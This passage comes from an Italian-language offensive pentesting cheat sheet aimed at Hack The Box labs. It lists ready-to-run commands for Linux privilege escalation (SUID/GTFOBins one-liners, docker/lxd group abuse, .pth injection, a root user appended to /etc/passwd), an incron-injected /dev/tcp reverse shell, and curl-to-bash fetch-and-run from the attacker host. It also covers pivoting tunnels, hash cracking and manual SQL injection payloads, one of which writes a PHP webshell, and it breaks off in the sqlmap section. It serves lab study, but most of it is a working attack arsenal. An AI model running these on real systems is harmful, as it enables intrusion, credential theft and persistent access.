python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'

# Se trovi cap_setuid su perl:
#> Stesso principio su perl: se ha cap_setuid, diventa root ed esegue una shell
#- POSIX::setuid(0) : imposta l'UID a 0 prima di lanciare la shell
perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/bash";'
```

#### 3. Binari con SUID / SGID Bit (`find`)
```bash
# Cerca tutti i binari con SUID bit impostato (eseguiti come utente proprietario, tipicamente root)
#> I binari SUID non standard sono il check classico: confronta ciascuno con la tabella GTFOBins qui sotto
#- find / -perm -u=s : trova i file con il bit SUID impostato
#- -type f : solo file regolari
find / -perm -u=s -type f 2>/dev/null

# Cerca tutti i binari con SGID bit impostato (eseguiti con i permessi del gruppo proprietario)
#> SGID dà i privilegi del gruppo proprietario: meno comune del SUID ma stesso principio di abuso
#- -perm -g=s : trova i file con il bit SGID impostato
find / -perm -g=s -type f 2>/dev/null

# Cerca SUID o SGID contemporaneamente (ottale /6000)
#> Un'unica ricerca equivalente alle due precedenti, comoda quando vuoi un solo comando da lanciare
#- -perm /6000 : trova i file con SUID OPPURE SGID impostati (6000 = setuid+setgid in ottale)
find / -perm /6000 -type f 2>/dev/null
```

> [!tip]- 🛠️ Tabella Rapida One-Liner GTFOBins per SUID/Sudo Comuni (Clicca per espandere)
> | Binario | Comando Istantaneo SUID | Comando Istantaneo Sudo |
> | :--- | :--- | :--- |
> | **`bash`** | `/path/to/bash -p` | `sudo bash` |
> | **`python3`** | `python3 -c 'import os; os.execl("/bin/sh", "sh", "-p")'` | `sudo python3 -c 'import os; os.system("/bin/sh")'` |
> | **`find`** | `find . -exec /bin/sh -p \; -quit` | `sudo find . -exec /bin/sh \; -quit` |
> | **`vim` / `vi`** | `vim -c ':py3 import os; os.execl("/bin/sh", "sh", "-pc", "reset; exec sh -p")'` | `sudo vim -c ':!/bin/sh'` |
> | **`env`** | `env /bin/sh -p` | `sudo env /bin/sh` |
> | **`cp`** | Sovrascrivi `/etc/passwd` con password nota | `sudo cp /bin/sh /tmp/sh && sudo chmod +s /tmp/sh` |
> | **`tar`** | `tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh` | `sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh` |
> | **`awk`** | `awk 'BEGIN {system("/bin/sh -p")}'` | `sudo awk 'BEGIN {system("/bin/sh")}'` |
> | **`perl`** | `perl -e 'exec "/bin/sh -p";'` | `sudo perl -e 'exec "/bin/sh";'` |
> | **`systemctl`** | Crea un file `.service` con `ExecStart=/bin/sh -c 'chmod +s /bin/bash'` | `sudo systemctl` → digita `!sh` nel pager |
> | **`less` / `more`** | Digita `!/bin/sh` durante la visualizzazione | `sudo less /etc/profile` → digita `!sh` |

---

### Livello 2: Gruppi Speciali di Sistema
Controlla con il comando `id` se il tuo utente appartiene a gruppi privilegiati:

```bash
# --- GRUPPO DOCKER ---
#> Essere nel gruppo docker equivale a root: monti l'intero filesystem host nel container e lo modifichi liberamente
# Crea un container con il filesystem root '/' dell'host montato in /mnt
#- -v /:/mnt : monta la root dell'host dentro il container in /mnt
#- --rm : rimuove il container all'uscita
#- -it : modalità interattiva con terminale
#- chroot /mnt sh : usa il filesystem host come root e apre una shell (sei root sull'host)
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
```

```bash
# --- GRUPPO LXD / LXC ---
#> Stesso principio di docker: nel gruppo lxd avvii un container privilegiato col disco host montato e sei root
# Inizializza lxd e importa un container Alpine privilegiato
#- lxc init ... -c security.privileged=true : crea un container privilegiato (senza isolamento degli UID)
#- config device add ... disk source=/ path=/mnt/root recursive=true : monta la root dell'host nel container
#- lxc exec ignite /bin/sh : apre una shell nel container da cui leggi/scrivi il filesystem host
lxc init alpine-image ignite -c security.privileged=true
lxc config device add ignite mydevice disk source=/ path=/mnt/root recursive=true
lxc start ignite && lxc exec ignite /bin/sh
```

```bash
# --- GRUPPO DISK ---
#> Il gruppo disk dà accesso raw al dispositivo: aggiri ogni permesso del filesystem leggendo il disco direttamente
# Accesso raw al disco /dev/sda per estrarre qualsiasi file
#- debugfs /dev/sda1 : apre il filesystem a basso livello (ignora i permessi del VFS)
#- -R '<comando>' : esegue un singolo comando debugfs ed esce (qui legge un file di root)
debugfs /dev/sda1 -R 'cat /root/root.txt'
```

```bash
# --- GRUPPO ADM / SHADOW ---
#> Il gruppo shadow legge /etc/shadow (hash di root craccabili offline); adm legge i log dove può finire di tutto
# Lettura diretta dei file di log o degli hash delle password
#- cat /etc/shadow : legge gli hash delle password (possibile se sei nel gruppo shadow)
#- grep -r : ricerca ricorsiva nei log; -n numero riga; -w parola intera; -i case-insensitive
cat /etc/shadow
grep -rnwi "password" /var/log/ 2>/dev/null
```

---

### Livello 3: Sudo Avanzato & Python Injection (.pth)

Quando uno script Python può essere eseguito con `sudo`, puoi abusare del meccanismo dei file `.pth`:
```bash
# 1. Controlla le directory del PYTHONPATH o le cartelle di moduli scrivibili:
#> I file .pth nel path dei moduli vengono eseguiti AUTOMATICAMENTE all'avvio di Python: cerca cartelle scrivibili qui
#- python3 -c 'import sys; print(sys.path)' : stampa le cartelle dove Python cerca i moduli (e i file .pth)
python3 -c 'import sys; print(sys.path)'

# 2. Se una directory di moduli/plugin è scrivibile (es. /opt/tools/plugins/), inietta un file .pth:
#> Un .pth con del codice Python viene eseguito al solo import: crea un bash SUID da innescare al prossimo avvio
#- echo "import os; os.system(...)" > root.pth : scrive nel .pth il codice Python eseguito all'import
#- cp /bin/bash ... && chmod +s : crea una copia di bash e le imposta il bit SUID
echo "import os; os.system('cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash')" > /opt/tools/plugins/root.pth

# 3. Esegui lo script autorizzato via sudo per innescare il payload:
#> Lo script che sudo -l ti permette di lanciare come root importerà il modulo e attiverà il tuo .pth
#- sudo /usr/bin/python3 <script> : esegue come root lo script consentito, che all'import attiva il tuo .pth
sudo /usr/bin/python3 /opt/tools/app.py

# 4. Ottieni la root shell:
#> Il bash SUID creato dal payload ti dà una shell root con `-p` (mantiene i privilegi)
#- /tmp/rootbash -p : lancia la bash SUID mantenendo i privilegi effettivi (-p) → shell root
/tmp/rootbash -p
```

> [!example]- 💡 Memo Reale HTB: SmartHire (Python .pth Injection)
> In *SmartHire*, il comando `sudo -l` permetteva di eseguire `/usr/bin/python3.10 /opt/tools/mlflow_ctl/mlflowctl.py status` senza password. La cartella `/opt/tools/mlflow_ctl/plugins/dev/` era scrivibile da utenti non privilegiati. Creando `/opt/tools/mlflow_ctl/plugins/dev/root.pth` contenente il payload SUID su `/tmp/bash`, all'avvio dell'interprete Python il codice è stato eseguito automaticamente come root.

---

### Livello 4: Automazione, Cronjobs & Demone Incron

#### 1. Demone Incron (`/etc/incron.d/`)
Ispeziona le regole del filesystem monitorate da `incron`:
```bash
# 1. Controlla regole attive di incron
#> incron è un cron ma basato su eventi filesystem: meno noto di crontab, spesso non viene controllato dagli admin
#- cat /etc/incron.d/* : legge tutte le regole incron; 2>/dev/null scarta l'errore se la cartella non esiste
cat /etc/incron.d/* 2>/dev/null

# 2. Se vedi una regola che monitora una cartella (es. su IN_CLOSE_WRITE esegue uno script root):
#> Se lo script root triggerato include (source) un file scrivibile, ci inietti la reverse shell
# E lo script root fa il 'source' (. /etc/...) di un file scrivibile, inietta il payload in quel file:
#- echo '...' >> file.conf : accoda (>>) la reverse shell al file incluso dallo script root
echo 'bash -i >& /dev/tcp/'$TUN0'/'$LPORT' 0>&1 &' >> /etc/percorso/file_incluso.conf

# 3. Triggera l'evento scrivendo nella cartella monitorata:
#> Scrivendo nella cartella monitorata fai scattare incron, che esegue lo script root con il tuo payload incluso
#- touch <file> : crea/aggiorna un file nella cartella monitorata, innescando l'evento incron (es. IN_CLOSE_WRITE)
touch /var/spool/cartella_monitorata/trigger_file
```

> [!example]- 💡 Memo Reale HTB: Connected (Incron & Sourced Script Injection)
> In *Connected*, l'enumerazione SUID ha evidenziato `incrontab`. La regola in `/etc/incron.d/` monitorava la scrittura di `/var/spool/asterisk/sysadmin/dahdi_restart`, eseguendo `/usr/sbin/sysadmin_dahdi_restart` da root. Tale script chiamava `/etc/init.d/dahdi`, che faceva `. /etc/dahdi/init.conf` (file con permessi di gruppo scrivibili da `asterisk`). Iniettando una reverse shell in `init.conf` e toccando il file di trigger, è stata ottenuta la shell di root.

#### 2. Cron Jobs & Systemd Timers
```bash
# Ispeziona i crontab standard e timer di sistema
#> Un job root che esegue uno script scrivibile o con path debole è privesc garantita: controlla sempre qui
#- cat /etc/crontab /etc/cron.*/* : legge il crontab di sistema e i job nelle cartelle cron.*
#- systemctl list-timers : elenca i timer systemd (il cron moderno)
cat /etc/crontab /etc/cron.*/* 2>/dev/null
systemctl list-timers 2>/dev/null
```

#### 3. Monitoraggio Processi Real-Time con `pspy64`
Fondamentale per scovare script root eseguiti periodicamente che non compaiono in `/etc/crontab`:
```bash
# 1. Scarica ed esegui pspy64 su /dev/shm:
#> Senza privilegi speciali, vedi tutti i processi che partono sul sistema in tempo reale
#- curl -s -o /dev/shm/pspy64 : scarica in silenzio il binario in RAM; chmod +x lo rende eseguibile
curl -s http://$TUN0/pspy64 -o /dev/shm/pspy64 && chmod +x /dev/shm/pspy64

# 2. Monitora comandi eseguiti con UID=0
#> Cattura cron/script root che non compaiono in /etc/crontab (timer custom, job avviati da altri servizi)
#- -p : monitora anche la creazione/morte dei processi
#- -f : monitora gli eventi sul filesystem
#- -i 1000 : intervallo di scansione in millisecondi
/dev/shm/pspy64 -pf -i 1000
```

---

### Livello 5: Servizi Locali, Debuggers & Sockets Avanzati

#### 0. Triage Porte Interne & Servizi Systemd (Vista Pulita da Utente Non-Root)
```bash
# Identifica porte locali e relativi servizi systemd associati (bypassando il mascheramento dei processi per non-root)
#> Porte solo-localhost sono servizi interni non esposti: mappa chi ascolta cosa prima di cercare privesc specifiche
#- ss -t -u -l : socket TCP e UDP solo in ascolto; -p processo, -n numerico, -e info estese
#- awk / column -t : riformatta l'output in colonne allineate (protocollo, indirizzo, servizio)
ss -tulpne | awk 'NR>1 {print $1, $5, $(NF-1)}' | column -t
```

#### 1. Node.js V8 Inspector (Porta Locale 9229)
Se un processo Node.js gira come root con `--inspect` abilitato su `127.0.0.1:9229`:
```bash
# 1. Sul Target: esponi la porta 9229 verso la tua macchina Kali con Chisel
#> La porta di debug Node è solo su localhost: devi portarla fino a te con un tunnel per raggiungerla
#- chisel client $TUN0:8000 : si collega al server Chisel sulla tua Kali
#- R:9229:127.0.0.1:9229 : reverse forward — porta 9229 su Kali → 9229 locale del target (debug Node)
./chisel client $TUN0:8000 R:9229:127.0.0.1:9229

# 2. Sulla tua macchina Kali: apri Google Chrome o Chromium e vai all'indirizzo:
#> Il debugger Node.js esegue codice JavaScript arbitrario nel contesto del processo: se gira come root, sei root
# chrome://inspect
# Clicca su 'Configure...' e aggiungi '127.0.0.1:9229'
# Clicca su 'Inspect' sul target comparso, apri la tab 'Console' ed esegui:
# require('child_process').execSync('cp /bin/bash /tmp/bash && chmod +s /tmp/bash');
```

> [!example]- 💡 Memo Reale HTB: Reactor (Node Inspector & Chisel)
> In *Reactor*, il processo root eseguiva un servizio Node.js con la porta di debug `9229` aperta su loopback. È stato avviato un tunnel Chisel inverso verso Kali, aperta la console `chrome://inspect` nel browser ed eseguito codice JavaScript arbitrario come root direttamente nel contesto del processo di sistema.

#### 2. Writable `/etc/passwd` (Creazione Utente Root Istantaneo)
Se il file `/etc/passwd` è scrivibile da utenti non privilegiati:
```bash
# Genera hash della password desiderata (es. 'password123')
#> /etc/passwd scrivibile = root istantaneo: generi l'hash della password che vuoi usare
#- openssl passwd -1 : genera un hash in formato MD5-crypt (compatibile con /etc/passwd)
#- -salt htb : usa un salt fisso (rende l'hash riproducibile)
PASS_HASH=$(openssl passwd -1 -salt htb password123)

# Aggiungi un nuovo account con UID:GID = 0:0
#> UID e GID 0 rendono il nuovo utente equivalente a root a tutti gli effetti
#- echo "...:0:0:...:/bin/bash" >> /etc/passwd : aggiunge una riga utente con UID/GID 0 (equivalente a root)
echo "root2:${PASS_HASH}:0:0:root:/root:/bin/bash" >> /etc/passwd

# Passa direttamente all'account root creato
#> Accedi con la password che hai scelto: root completo senza craccare nulla
#- su - root2 : diventa l'utente root2 appena creato (il trattino carica l'ambiente di login completo)
su - root2
```

#### 3. Unix Domain Sockets con Duplicazione Descrittori (`SCM_RIGHTS`)
Se un demone root comunica via socket Unix locale (`/run/app.sock`) passando file descriptors tramite ancillary data `SCM_RIGHTS`, puoi ricevere direttamente il descrittore del file riservato dal kernel.

> [!example]- 💡 Memo Reale HTB: Paperwork (SCM_RIGHTS & Unix Sockets)
> In *Paperwork*, un demone root in ascolto su `/run/paperwork/mgmt.sock` inviava file descriptor aperti di file protetti (come `/etc/paperwork/admin_pins.conf`) tramite socket ancillary data `SCM_RIGHTS`. Uno script Python client collegato al socket ha duplicato il descrittore ricevuto dal kernel, leggendo il file di root senza permessi diretti sul filesystem.

---

### Livello 6: Automated Enumeration (LinPEAS & Triage Visivo)

```bash
# Esecuzione diretta in memoria senza salvare il file su disco:
#> Quando i check manuali sono esauriti: LinPEAS trova in automatico ciò che potresti aver trascurato
#- curl -s ... | bash : scarica ed esegue lo script al volo, senza scriverlo su disco
#- | tee /dev/shm/linpeas_out.txt : mostra l'output e ne salva una copia in RAM per rileggerlo
curl -s http://$TUN0/linpeas.sh | bash | tee /dev/shm/linpeas_out.txt

# --- GUIDA AL TRIAGE VISIVO LINPEAS ---
#> Non leggere tutto l'output: il colore guida l'attenzione dove serve davvero
# Ignora il 95% del testo. Cerca ESCLUSIVAMENTE le evidenze evidenziate in:
# 🟥 RED/YELLOW: 99% vettore diretto di Privilege Escalation (Sudo, SUID non standard, Capabilities, CVE note)
# 🟥 RED: Elemento anomalo che merita approfondimento immediato
```

---

### Livello 7: Kernel & FUSE Exploits

Se il kernel è datato o vulnerabile a bug locali noti:
```bash
# Controlla la versione esatta del kernel:
#> Ultima risorsa quando nient'altro funziona: la versione esatta ti dice se è vulnerabile a un exploit kernel noto
#- uname -a : stampa tutte le info di sistema (kernel, versione, architettura)
uname -a

# --- SHARED OBJECT (.so) HIJACKING & RPATH ---
# 1. Controlla se il binario SUID ha RPATH o RUNPATH configurati verso cartelle scrivibili:
#> Un RPATH scrivibile fa caricare al binario SUID una libreria tua invece di quella di sistema: RCE come root
#- readelf -d : mostra la sezione dinamica dell'ELF (dipendenze, RPATH/RUNPATH)
#- grep -E 'RPATH|RUNPATH' : filtra i percorsi di ricerca delle librerie incorporati nel binario
readelf -d /path/to/binary 2>/dev/null | grep -E 'RPATH|RUNPATH'

# 2. Identifica librerie mancanti caricate all'avvio con strace:
#> Se il binario cerca una .so che non esiste, puoi fornirla tu nel punto giusto e farla eseguire
#- strace : traccia le chiamate di sistema del binario
#- grep -iE 'open|access|no such file' : filtra i tentativi di apertura di file/librerie mancanti
strace /path/to/binary 2>&1 | grep -iE 'open|access|no such file'

# 3. Compila la libreria mancante con payload root:
#> Piazzata la libreria mancante con codice tuo, il binario SUID la carica ed esegue il tuo payload come root
# gcc -fPIC -shared -o /path/scrivibile/libmissing.so /tmp/pe.c

# Vulnerabilità locali classiche:
#> I tre exploit kernel più frequenti su macchine HTB datate: verifica sempre la versione prima di tentarli
# - OverlayFS FUSE (CVE-2023-0386): Kernel Ubuntu 5.15 / 5.19 (testato in TwoMillion)
# - Dirty Pipe (CVE-2022-0847): Kernel Linux 5.8 < 5.16.11
# - PwnKit (CVE-2021-4034): Polkit pkexec (presente ovunque su vecchie distro)
```

> [!faq] ❓ Troubleshooting PrivEsc — Quando nessun vettore sembra funzionare
> 1. Hai controllato `pspy64` per almeno 2-3 minuti per vedere se ci sono script root intermittenti?
> 2. Hai cercato file modificati negli ultimi 10 minuti (`find / -mmin -10 -type f 2>/dev/null`)?
> 3. Ci sono database interni (MySQL, Postgres, Redis) in cui l'utente root usa la stessa password di sistema?
> 4. Hai controllato tutti i file di configurazione in `/opt/`, `/var/www/` e `/etc/` alla ricerca di script con permessi di scrittura?

---

## 8. Pivoting & Port Forwarding

Utilizza questi strumenti per inoltrare porte locali o accedere a subnet interne non raggiungibili direttamente.

### 8.1 Chisel (Reverse Tunneling & SOCKS5 Proxy)
```bash
# 1. Sulla tua macchina Kali (avvia il Server Chisel in ascolto):
#> Apri il lato server del tunnel: sarà il client sul target a collegarsi qui, attraversando firewall in uscita
#- chisel server : avvia il lato server del tunnel
#- -p 8000 : porta di ascolto del server
#- --reverse : consente ai client reverse port forward/socks (necessario per il pivoting in uscita)
chisel server -p 8000 --reverse

# 2. Sul Target (connettiti al server Kali):
# Opzione A: Reverse Port Forward di una singola porta locale (es. porta 9229 o 8080):
#> Porta una singola porta interna del target fino a te: utile per raggiungere un servizio specifico (es. debugger)
#- chisel client $TUN0:8000 : si collega al server Chisel sulla tua Kali
#- R:9229:127.0.0.1:9229 : reverse forward — porta 9229 su Kali → 9229 locale del target
./chisel client $TUN0:8000 R:9229:127.0.0.1:9229

# Opzione B: SOCKS5 Proxy completo per raggiungere tutta la rete interna:
#> Monta un proxy SOCKS5 completo: con proxychains navighi liberamente l'intera subnet interna dietro il target
#- R:socks : apre un proxy SOCKS5 reverse su Kali (porta default 1080) che esce dalla rete del target
./chisel client $TUN0:8000 R:socks
# Poi usa su Kali: proxychains <comando> (configurando 'socks5 127.0.0.1 1080' in /etc/proxychains4.conf)
```

### 8.2 SSH Port Forwarding
```bash
# --- Local Port Forwarding (Porta remota portata in locale su Kali) ---
#> Se hai già accesso SSH al target, porti una sua porta interna fino a te senza installare altri tool
#- -L 8080:127.0.0.1:8080 : la porta 8080 locale (Kali) inoltra alla 8080 vista dal target
#- -N : nessun comando remoto (solo tunnel); -f manda ssh in background
ssh -L 8080:127.0.0.1:8080 $USER@$IP -N -f

# --- Dynamic SOCKS Proxy (Tunnel SOCKS completo via SSH) ---
#> Un solo tunnel SSH diventa un proxy SOCKS verso tutta la rete raggiungibile dal target: zero tool aggiuntivi sul target
#- -D 1080 : apre un proxy SOCKS dinamico sulla porta 1080 locale
#- -N -f : nessun comando remoto, in background
ssh -D 1080 $USER@$IP -N -f                             # Usalo con proxychains!

# --- Remote Port Forwarding (Porta Kali esposta sul Target) ---
#> Esponi un tuo servizio (es. listener) sul target: utile quando è il target a dover raggiungere te
#- -R 4444:127.0.0.1:4444 : la porta 4444 sul lato remoto inoltra alla 4444 locale (Kali)
#- -N -f : nessun comando remoto, in background
ssh -R 4444:127.0.0.1:4444 attacker@$TUN0 -N -f
```

### 8.3 Socat Port Redirection
```bash
# Reindirizza il traffico dalla porta 8080 del target verso la porta 80 della macchina Kali:
#> Alternativa leggera quando chisel/ligolo non sono disponibili: socat fa da redirect puro, senza tunnel criptato
#- TCP-LISTEN:8080 : resta in ascolto sulla porta 8080 del target
#- fork : gestisce più connessioni in parallelo (una nuova istanza per client)
#- TCP:$TUN0:80 : inoltra ogni connessione verso la porta 80 di Kali
socat TCP-LISTEN:8080,fork TCP:$TUN0:80 &
```

### 8.4 Ligolo-ng (Modern Pivoting via Interfaccia TUN)
Ligolo-ng crea un'interfaccia di rete TUN su Kali permettendo di raggiungere la rete interna bersaglio senza dover usare `proxychains`:
```bash
# 1. Sulla tua macchina Kali: setup interfaccia TUN e avvio Proxy
#> Crei un'interfaccia di rete reale: niente proxychains, instradi il traffico come fosse una VPN verso la rete interna
#- ip tuntap add ... mode tun ligolo : crea l'interfaccia TUN chiamata "ligolo"
#- ip link set ligolo up : attiva l'interfaccia
#- ligolo-proxy -selfcert : avvia il proxy con un certificato TLS autofirmato
#- -laddr 0.0.0.0:11601 : indirizzo e porta su cui il proxy attende gli agent
sudo ip tuntap add user $(whoami) mode tun ligolo
sudo ip link set ligolo up
./ligolo-proxy -selfcert -laddr 0.0.0.0:11601

# 2. Sul Target: connessione dell'Agent verso Kali
#> L'agente sul target apre il tunnel verso il tuo proxy: da qui in poi la rete interna è raggiungibile da Kali
#- -connect $TUN0:11601 : si collega al proxy Ligolo sulla tua Kali
#- -ignore-cert : ignora la verifica del certificato autofirmato del proxy
./ligolo-agent -connect $TUN0:11601 -ignore-cert

# 3. Nella console ligolo-proxy su Kali: seleziona sessione e aggiungi rotta:
#> Attivi la sessione e instradi la subnet interna attraverso l'interfaccia tun: ora la raggiungi con qualsiasi tool
# session -> 1 -> start
# In un altro terminale su Kali: sudo ip route add 172.16.1.0/24 dev ligolo
```

---

## 9. Password Cracking & Post-Loot

### 9.1 Hashcat — Modalità Comuni & Regole di Mutazione
```bash
# --- CRACKING HASH LINUX SHADOW ---
# SHA-512 crypt ($6$):
#> Il formato più comune in /etc/shadow sulle distro moderne: -r applica mutazioni per aumentare le probabilità di successo
#- -m 1800 : modalità hash sha512crypt ($6$)
#- hashes.txt : file con gli hash da craccare; poi la wordlist
#- -r <rule> : applica un file di regole di mutazione alle parole
#- -O : ottimizzazione kernel (più veloce, limita la lunghezza massima della password)
hashcat -m 1800 hashes.txt /usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt -r /usr/share/hashcat/rules/best66.rule -O

# MD5 crypt ($1$):
#> Formato più datato ($1$), ancora presente su sistemi vecchi: molto più veloce da craccare dello SHA-512
#- -m 500 : modalità hash md5crypt ($1$)
hashcat -m 500 hashes.txt /usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt -O

# Yescrypt ($y$):
#> Formato più recente nelle distro aggiornate (Debian 12+, Ubuntu 22.04+): riconoscilo dal prefisso $y$
#- -m 32000 : modalità hash yescrypt ($y$)
hashcat -m 32000 hashes.txt /usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt

# --- CRACKING DATABASE HASHES ---
# MySQL 4.1+:
#> Dump di credenziali da un database MySQL: questo è il formato hash usato dalla colonna password
#- -m 300 : modalità hash MySQL 4.1+ (SHA1 doppio)
hashcat -m 300 hashes.txt /usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt

# SHA-1 generico (con mutazioni best66):
#> SHA-1 puro è velocissimo da craccare: usalo quando l'hash trovato non ha un formato più specifico riconoscibile
#- -m 100 : modalità hash SHA1 generico
hashcat -m 100 hashes.txt /usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt -r /usr/share/hashcat/rules/best66.rule -O
```

### 9.2 John the Ripper (Chiavi SSH, ZIP, PDF)
```bash
# --- CRACKING CHIAVE PRIVATA SSH PROTETTA DA PASSPHRASE ---
#> Una chiave SSH trovata ma protetta da passphrase non serve a nulla finché non la cracchi: john prova la wordlist
#- ssh2john id_rsa : converte la chiave privata in un hash craccabile da john
#- john --wordlist=<file> : tenta le parole della wordlist contro l'hash
#- john --show : mostra le password già craccate (lette dal file pot)
ssh2john id_rsa > id_rsa.hash
john --wordlist=/usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt id_rsa.hash
john --show id_rsa.hash

# --- CRACKING ARCHIVI ZIP E FILE PDF ---
#> Stesso principio su file protetti da password: estrai l'hash con lo script *2john dedicato e craccalo con john
#- zip2john / pdf2john : estraggono l'hash della password dall'archivio/PDF
#- john --wordlist=<file> : cracca l'hash estratto con la wordlist
zip2john file.zip > zip.hash && john --wordlist=/usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt zip.hash
pdf2john file.pdf > pdf.hash && john --wordlist=/usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt pdf.hash
```

> [!tip]- 🐍 Script Python per Cracking Hash PBKDF2 Personalizzati (Clicca per espandere)
> ```python
> import hashlib
> from passlib.hash import pbkdf2_sha256
> 
> wordlist_path = "/usr/share/seclists/Passwords/Leaked-Databases/rockyou.txt"
> target_hash = "$pbkdf2-sha256$29000$..."
> 
> with open(wordlist_path, 'r', encoding='latin-1') as f:
>     for line in f:
>         password = line.strip()
>         if pbkdf2_sha256.verify(password, target_hash):
>             print(f"
[+] PASSWORD TROVATA: {password}")
>             break
> ```

---

## 10. Flags & Evidenze per il Report

Una volta ottenuto l'accesso `root`, recupera le flag e valida le evidenze:

```bash
# 1. Recupero Flag Utente e Root
#- echo -n : stampa l'etichetta senza andare a capo (la flag appare sulla stessa riga)
#- cat ... 2>/dev/null : legge la flag scartando l'errore se il percorso non esiste
#- || : se il primo cat fallisce, prova il percorso alternativo
echo -n "[+] User Flag: " && cat /home/*/user.txt 2>/dev/null || cat /root/user.txt 2>/dev/null
echo -n "[+] Root Flag: " && cat /root/root.txt 2>/dev/null

# 2. Verifica Integrità Hash SHA256 delle Flag
#- sha256sum <file...> : calcola l'hash SHA256 delle flag (prova che le hai davvero lette)
sha256sum /home/*/user.txt /root/root.txt 2>/dev/null

# 3. Snapshot dell'identità finale e del sistema
#- id : conferma di essere root (uid=0); hostname il nome macchina; ip a le interfacce di rete
id && hostname && ip a
```

---

## 11. Web Exploitation — Arsenale Offensivo

Attacchi applicativi web: le stesse tecniche del corso di Ethical Hacking (SQLi, Command Injection, SSRF, XSS, LFI) più SSTI, XXE, File Upload, JWT e deserializzazione. Imposta prima `export URL="http://$DOMAIN"` per riuso rapido.

### 11.1 Scanner Web Specializzati (Nikto, WhatWeb, WPScan, Nuclei)
Fingerprinting e vulnerability scanning mirato dopo il content discovery:
```bash
# 1. Fingerprint tecnologico completo (header, CMS, versioni)
#> Identifica CMS, linguaggio e versioni: orienta subito la ricerca di exploit mirati
#- whatweb -a 3 : livello di aggressività 3 (sonda più a fondo, più richieste)
whatweb -a 3 http://$DOMAIN

# 2. Nikto — scan vulnerabilità note su web server
#> Scanner veloce di misconfig e file pericolosi: rumoroso ma trova spesso quick win
#- -h <host> : host/URL bersaglio da scansionare
#- -o scans/nikto.txt : salva il report su file
nikto -h http://$DOMAIN -o scans/nikto.txt

# 3. Nuclei — template-based scanning (CVE, misconfig, exposures)
#> Migliaia di template per CVE ed esposizioni note: ottimo per un secondo passaggio mirato
#- -u <url> : URL bersaglio
#- -o scans/nuclei.txt : salva i risultati su file
nuclei -u http://$DOMAIN -o scans/nuclei.txt

# 4. WPScan — enumerazione utenti, plugin e temi WordPress vulnerabili
#> Su WordPress elenca utenti e plugin/temi con CVE note: il vettore è quasi sempre un plugin
#- --url <url> : sito WordPress bersaglio
#- --enumerate u,ap,at : enumera utenti (u), tutti i plugin (ap) e tutti i temi (at)
#- --plugins-detection aggressive : rilevamento plugin aggressivo (prova più path, trova anche quelli nascosti)
wpscan --url http://$DOMAIN --enumerate u,ap,at --plugins-detection aggressive

# 5. WPScan — brute force password su utente trovato
#> Prova le password sull'utente scoperto via XML-RPC/wp-login: cerca credenziali deboli admin
#- -U admin : utente bersaglio del brute force
#- -P <wordlist> : wordlist di password da provare
wpscan --url http://$DOMAIN -U admin -P /usr/share/wordlists/rockyou.txt
```

### 11.2 SQL Injection Manuale (Detection, UNION, Error, Blind)
Payload di test e sfruttamento manuale da inserire nei parametri vulnerabili:
```bash
# 1. Detection rapida — rompere e riparare la query
#> Se un apice solo dà errore e due no, il parametro è iniettabile: primo test su ogni input
'      "      `      \      ')      ' OR '1'='1      1 OR 1=1-- -

# 2. Bypass login autenticazione
#> Rende la condizione WHERE sempre vera per entrare senza password; `-- -` commenta il resto
admin' -- -      admin' #      ' OR 1=1 LIMIT 1-- -

# 3. UNION — trova il numero di colonne (incrementa fino a errore/ok)
#> UNION richiede lo stesso numero di colonne: alza ORDER BY finché va in errore per contarle
' ORDER BY 1-- -      ' UNION SELECT NULL-- -      ' UNION SELECT NULL,NULL,NULL-- -

# 4. UNION — fingerprint DB (versione, utente, database corrente)
#> Mostra versione, utente DB e nome database nelle colonne visibili: capisci con cosa hai a che fare
' UNION SELECT @@version,user(),database()-- -

# 5. UNION — enumerazione tabelle e colonne (MySQL information_schema)
#> information_schema è il catalogo del DB: da qui ricavi i nomi reali di tabelle e colonne
' UNION SELECT table_name,2,3 FROM information_schema.tables WHERE table_schema=database()-- -
' UNION SELECT column_name,2,3 FROM information_schema.columns WHERE table_name='users'-- -

# 6. UNION — dump credenziali
#> Estrae username e password dalla tabella trovata: l'obiettivo finale dell'injection
' UNION SELECT username,password,3 FROM users-- -

# 7. Error-based (MySQL extractvalue)
#> Quando l'output non è visibile ma gli errori sì: i dati trapelano nel messaggio d'errore XPATH
' AND extractvalue(1,concat(0x7e,(SELECT database())))-- -

# 8. Boolean/Time-based blind (MySQL)
#> Nessun output né errore: deduci i dati dalla risposta (vero/falso) o dal ritardo di SLEEP
' AND 1=1-- -      ' AND 1=2-- -      ' AND SLEEP(5)-- -

# 9. RCE / lettura file (richiede FILE privilege)
#> Se il DB ha il privilegio FILE: leggi file di sistema o scrivi una webshell nella webroot
' UNION SELECT LOAD_FILE('/etc/passwd'),2,3-- -
' UNION SELECT "<?php system($_GET['c']); ?>",2,3 INTO OUTFILE '/var/www/html/sh.php'-- -
```

### 11.3 sqlmap — Automazione Completa
Sfruttamento automatico dell'SQL injection. Salva prima la richiesta da Burp in `req.txt`:
```bash
# 1. Test base su parametro GET (prendi dati ed enumera i DB)
#> `--batch` risponde automaticamente alle domande; `--dbs` elenca i database una volta confermata l'injection
#- -u "<url>" : URL con il parametro da testare
#- --batch : risponde automaticamente a tutte le domande con il default
#- --dbs : elenca i database disponibili
sqlmap -u "http://$DOMAIN/page.php?id=1" --batch --dbs

# 2. Da richiesta Burp salvata (gestisce POST, cookie, header)
#> Il modo più affidabile: salva la richiesta completa da Burp e sqlmap testa ogni parametro/cookie/header
#- -r req.txt : carica la richiesta HTTP completa da file (metodo, header, cookie, body)
sqlmap -r req.txt --batch --dbs

# 3. Enumerazione progressiva: tabelle → colonne → dump
#> Scendi di livello: dal database alle tabelle, poi alle colonne, infine estrai i dati scelti
#- -D <DB> : seleziona il database; --tables ne elenca le tabelle
#- -T users --columns : elenca le colonne della tabella indicata
